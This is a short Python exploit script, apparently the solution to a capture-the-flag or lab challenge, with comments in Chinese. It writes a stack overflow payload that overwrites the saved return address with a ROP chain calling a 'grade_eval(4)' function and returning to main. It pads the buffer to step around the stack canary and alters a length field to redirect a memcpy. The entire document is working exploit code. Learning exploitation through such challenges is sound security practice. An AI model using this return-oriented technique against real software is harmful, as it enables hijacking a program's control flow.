import struct
import sys

POP_RDI_RET = 0x4018A3          # pop rdi ; ret
GRADE_EVAL = 0x401677           # grade_eval(4)
MAIN = 0x4017F5                 # grade_eval 返回后回到 main
LEN_OFFSET = 0x100              # f.len 相对 expression 的偏移
NEW_LEN = 0xA0                  # 让 memcpy 的目标刚好是 rbp


def p32(value):
    return struct.pack("<I", value)


def p64(value):
    return struct.pack("<Q", value)


frame = b"B" * 8                # saved rbp
frame += p64(POP_RDI_RET)       # saved rip -> pop rdi ; ret
frame += p64(4)                 # rdi = 4
frame += p64(GRADE_EVAL)        # grade_eval
frame += p64(MAIN)              # grade_eval 的返回地址
frame += b"C" * (LEN_OFFSET - len(frame))   # 不越过 canary
frame += p32(NEW_LEN)           # f.len = 0xa0

sys.stdout.buffer.write(frame + b"\n")
